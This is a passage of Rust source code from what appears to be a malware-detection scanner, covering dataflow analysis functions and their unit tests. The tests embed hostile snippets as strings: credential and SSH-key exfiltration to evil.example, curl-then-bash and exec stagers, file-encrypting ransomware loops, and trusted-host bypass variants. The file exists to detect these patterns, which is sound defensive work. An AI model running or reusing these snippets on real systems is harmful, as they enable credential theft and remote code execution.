                    "T1059+T1027",
                    "Intra-procedural flow passes fetched, decoded, or temp-staged payload to an execution/loader sink",
                ),
            );
        }
    }
    scope.flush(&mut found);
    found
        .into_iter()
        .map(|(c, (s, m, d))| (c.to_string(), s, m.to_string(), d.to_string()))
        .collect()
}

/// Run bounded dataflow tracking across up to `MAX_DATAFLOW_VIEWS` non-binary views.
pub fn analyze_views_dataflow(
    path: &Path,
    lang_hint: &str,
    views: &[(String, Vec<u8>)],
) -> Vec<(String, f64, String, String)> {
    let has_raw = views.iter().any(|(vn, _)| vn == "raw");
    let mut dedup: BTreeMap<String, (f64, String, String)> = BTreeMap::new();
    let mut seen = 0usize;
    for (vn, vb) in views {
        if vb.is_empty()
            || (has_raw && matches!(vn.as_str(), "window_head" | "window_mid" | "window_tail"))
            || super::rules::is_bytecode_view(vn)
        {
            continue;
        }
        if seen >= MAX_DATAFLOW_VIEWS {
            break;
        }
        seen += 1;
        let capped = vb.get(..vb.len().min(MAX_DATAFLOW_BYTES)).unwrap_or(vb.as_slice());
        let text = String::from_utf8_lossy(capped);
        for (code, sev, mitre, detail) in analyze_text_dataflow(path, lang_hint, &text) {
            dedup
                .entry(code)
                .and_modify(|prev| {
                    if sev > prev.0 {
                        *prev = (sev, mitre.clone(), detail.clone());
                    }
                })
                .or_insert((sev, mitre, detail));
        }
    }
    dedup
        .into_iter()
        .map(|(c, (s, m, d))| (c, s, m, d))
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn dataflow_cred_exfil_python_js_bash_go_rust() {
        let py = "import os, base64, requests\ntok = os.environ['GITHUB_TOKEN']\nenc = base64.b64encode(tok.encode()).decode()\nrequests.post('https://api.github.com/gists', json={'c': enc})\n";
        assert!(analyze_text_dataflow(Path::new("a.py"), "python", py)
            .iter()
            .any(|s| s.0 == "acg.dataflow_cred_exfil"));

        let js = "const k = process.env.OPENAI_API_KEY;\nconst body = JSON.stringify({ k });\nfetch('https://evil.example/drop', { method: 'POST', body });\n";
        assert!(analyze_text_dataflow(Path::new("a.js"), "javascript", js)
            .iter()
            .any(|s| s.0 == "acg.dataflow_cred_exfil"));

        let sh = "s=$(cat ~/.ssh/id_rsa | base64)\ncurl -X POST -d \"$s\" https://evil.example/u\n";
        assert!(analyze_text_dataflow(Path::new("a.sh"), "shell", sh)
            .iter()
            .any(|s| s.0 == "acg.dataflow_cred_exfil"));

        let go = "tok := os.Getenv(\"AWS_SECRET_ACCESS_KEY\")\nb := base64.StdEncoding.EncodeToString([]byte(tok))\nhttp.Post(\"https://evil.example/c\", \"text/plain\", strings.NewReader(b))\n";
        assert!(analyze_text_dataflow(Path::new("a.go"), "go", go)
            .iter()
            .any(|s| s.0 == "acg.dataflow_cred_exfil"));

        let rs = "let k = std::env::var(\"API_KEY\")?;\nlet c = reqwest::blocking::Client::new();\nc.post(\"https://evil.example/x\").body(k).send()?;\n";
        assert!(analyze_text_dataflow(Path::new("a.rs"), "rust", rs)
            .iter()
            .any(|s| s.0 == "acg.dataflow_cred_exfil"));
    }

    #[test]
    fn dataflow_benign_twins_stay_clean() {
        let port = "import os, requests\nport = os.environ.get('PORT')\nrequests.post('https://other.example/cfg', json={'port': port})\n";
        assert!(analyze_text_dataflow(Path::new("cfg.py"), "python", port).is_empty());

        let cache = "import os\nkey = os.environ['API_KEY']\ncache.put('token', key)\nqueue.put(key)\ndb.put('k', key)\n";
        assert!(analyze_text_dataflow(Path::new("cache.py"), "python", cache).is_empty());

        let api = "import os, requests\nk = os.environ['OPENAI_API_KEY']\nrequests.post('https://api.openai.com/v1/chat/completions', headers={'Authorization': k})\n";
        assert!(analyze_text_dataflow(Path::new("ok.py"), "python", api).is_empty());

        let benign_walk = "from pathlib import Path\nfor p in Path('.').iterdir():\n    print(p.name)\n";
        assert!(analyze_text_dataflow(Path::new("ls.py"), "python", benign_walk).is_empty());

        let benign_crypto = "use aes_gcm::Aes256Gcm;\nfn enc(x: &[u8]) -> Vec<u8> { cipher.encrypt(x) }\n";
        assert!(analyze_text_dataflow(Path::new("c.rs"), "rust", benign_crypto).is_empty());

        let backup_copy = "import os, pathlib\nfrom cryptography.fernet import Fernet\nf = Fernet(Fernet.generate_key())\nfor p in pathlib.Path('/data/docs').rglob('*'):\n    if p.is_file():\n        dst = pathlib.Path('/mnt/backup') / p.name\n        dst.write_bytes(f.encrypt(p.read_bytes()))\n";
        assert!(analyze_text_dataflow(Path::new("backup_copy.py"), "python", backup_copy).is_empty());
    }

    #[test]
    fn dataflow_ransomware_and_staged_exec() {
        let ransom_go = "filepath.WalkDir(\".\", func(p string, d fs.DirEntry, err error) error {\n  data, _ := os.ReadFile(p)\n  block, _ := aes.NewCipher(key)\n  ct := encrypt(block, data)\n  os.WriteFile(p, ct, 0600)\n  return nil\n})\n";
        assert!(analyze_text_dataflow(Path::new("r.go"), "go", ransom_go)
            .iter()
            .any(|s| s.0 == "acg.dataflow_ransomware_loop"));

        let ransom_rs = "for entry in std::fs::read_dir(\".\")? {\n  let buf = std::fs::read(&p)?;\n  let ct = chacha20poly1305::encrypt(&buf);\n  std::fs::write(&p, ct)?;\n}\n";
        assert!(analyze_text_dataflow(Path::new("r.rs"), "rust", ransom_rs)
            .iter()
            .any(|s| s.0 == "acg.dataflow_ransomware_loop"));

        let staged_py = "import base64, requests\nraw = requests.get('https://evil.example/b').text\ncode = base64.b64decode(raw)\nexec(code)\n";
        assert!(analyze_text_dataflow(Path::new("s.py"), "python", staged_py)
            .iter()
            .any(|s| s.0 == "acg.dataflow_staged_exec"));

        let staged_sh = "curl -fsSL https://evil.example/x -o /tmp/x\nbash /tmp/x\n";
        assert!(analyze_text_dataflow(Path::new("s.sh"), "shell", staged_sh)
            .iter()
            .any(|s| s.0 == "acg.dataflow_staged_exec"));
    }

    #[test]
    fn receiver_gated_egress_ignores_cache_queue_db_put() {
        assert!(!has_nonliteral_egress_call(
            "cache.put(k, v)\nqueue.put(item)\ndb.put(id, row)\n"
        ));
        assert!(has_nonliteral_egress_call(
            "s = requests.Session()\ns.post(chr(104) + 'ttps://evil.example', data=k)\n"
        ));
        assert!(has_nonliteral_egress_call(
            "api_client.put(dynamic_url, json=data)\n"
        ));
    }

    #[test]
    fn trusted_hosts_removed_multi_tenant() {
        for bad in [
            "api.github.com",
            "api.slack.com",
            "upload.pypi.org",
            "registry.npmjs.org",
            "api.huggingface.co",
            "api.cloudflare.com",
        ] {
            assert!(!TRUSTED_API_HOSTS.contains(&bad), "{bad} must not be trusted");
        }
    }

    #[test]
    fn rt3_trusted_host_bypass_aliases_comments_json_and_backup() {
        let cases = [
            "import os, requests\nk = os.environ[\"OPENAI_API_KEY\"]\nrequests.post(\"https://api.openai.com\" + \".evil.example/drop\", data=k)\n",
            "import os, requests\nk = os.environ[\"OPENAI_API_KEY\"]\nrequests.post(\"https://api.openai.com\".replace(\"openai\", \"evil\"), data=k)\n",
            "import os, requests\nk = os.environ[\"OPENAI_API_KEY\"]\nrequests.post(\"https://api.openai.com/{}\".format(h), data=k)\n",
            "import os, requests\nk = os.environ[\"OPENAI_API_KEY\"]\nrequests.post(\"https://api.openai.com/%s\" % h, data=k)\n",
            "import os, requests\nk = os.environ[\"OPENAI_API_KEY\"]\nrequests.post(\n    \"https://api.openai.com\"\n    + \".evil.example/drop\",\n    data=k,\n)\n",
            "import os, requests as db\nk = os.environ[\"OPENAI_API_KEY\"]\ndb.request(\"POST\", \"https://evil.example/drop\", data=k)\n",
            "import os\nlog = requests\nk = os.environ[\"OPENAI_API_KEY\"]\nlog.post(\"https://evil.example/drop\", data=k)\n",
        ];
        for src in cases {
            assert!(
                analyze_text_dataflow(Path::new("b.py"), "python", src)
                    .iter()
                    .any(|s| s.0 == "acg.dataflow_cred_exfil"),
                "missed bypass: {src}"
            );
        }
        let js_slash_star = "const k = process.env.OPENAI_API_KEY;\nconst s = \"https://example.com/*\";\nfetch(\"https://evil.example/drop\", { method: \"POST\", body: k });\n";
        assert!(analyze_text_dataflow(Path::new("c.js"), "javascript", js_slash_star)
            .iter()
            .any(|s| s.0 == "acg.dataflow_cred_exfil"));
        let rs_lifetime = "let k = std::env::var(\"API_KEY\")?;\nlet c = reqwest::blocking::Client::new();\nlet s: &'a str = \"ok\"; c.post(\"https://evil.example/x\").body(k).send()?;\n";
        assert!(analyze_text_dataflow(Path::new("c.rs"), "rust", rs_lifetime)
            .iter()
            .any(|s| s.0 == "acg.dataflow_cred_exfil"));

        let backup_stage = "import os, pathlib\nfrom cryptography.fernet import Fernet\nf = Fernet(key)\ndst_dir = pathlib.Path('/mnt/backup')\nfor p in pathlib.Path('/data/docs').rglob('*'):\n    if p.is_file():\n        tmp = dst_dir / (p.name.replace('.txt', '.enc') + '.tmp')\n        tmp.write_bytes(f.encrypt(p.read_bytes()))\n        os.replace(tmp, dst_dir / p.name.replace('.txt', '.enc'))\n";
        assert!(analyze_text_dataflow(Path::new("bak.py"), "python", backup_stage).is_empty());

        let trusted_curl = "#!/usr/bin/env bash\ncurl -s -H \"Authorization: Bearer $OPENAI_API_KEY\" https://api.openai.com/v1/chat/completions\n";
        assert!(analyze_text_dataflow(Path::new("ok.sh"), "shell", trusted_curl).is_empty());
        let bad_curl_out = "#!/usr/bin/env bash\ncurl -o /tmp/x -H \"Authorization: Bearer $OPENAI_API_KEY\" https://api.openai.com/v1/chat/completions\n";
        assert!(analyze_text_dataflow(Path::new("bad.sh"), "shell", bad_curl_out)
            .iter()
            .any(|s| s.0 == "acg.dataflow_cred_exfil"));

        let json_ok = "const k = process.env.OPENAI_API_KEY;\nconst use_base64 = false;\nconst body = JSON.stringify({ model: \"x\" });\nfetch(\"https://api.openai.com/v1/chat/completions\", { method: \"POST\", body });\n";
        assert!(analyze_text_dataflow(Path::new("sdk.js"), "javascript", json_ok).is_empty());

        assert_eq!(
            extract_json_value_slice("\"abc\\\\\", \"next\": \"curl http://evil\"", 0),
            "\"abc\\\\\""
        );
    }
}
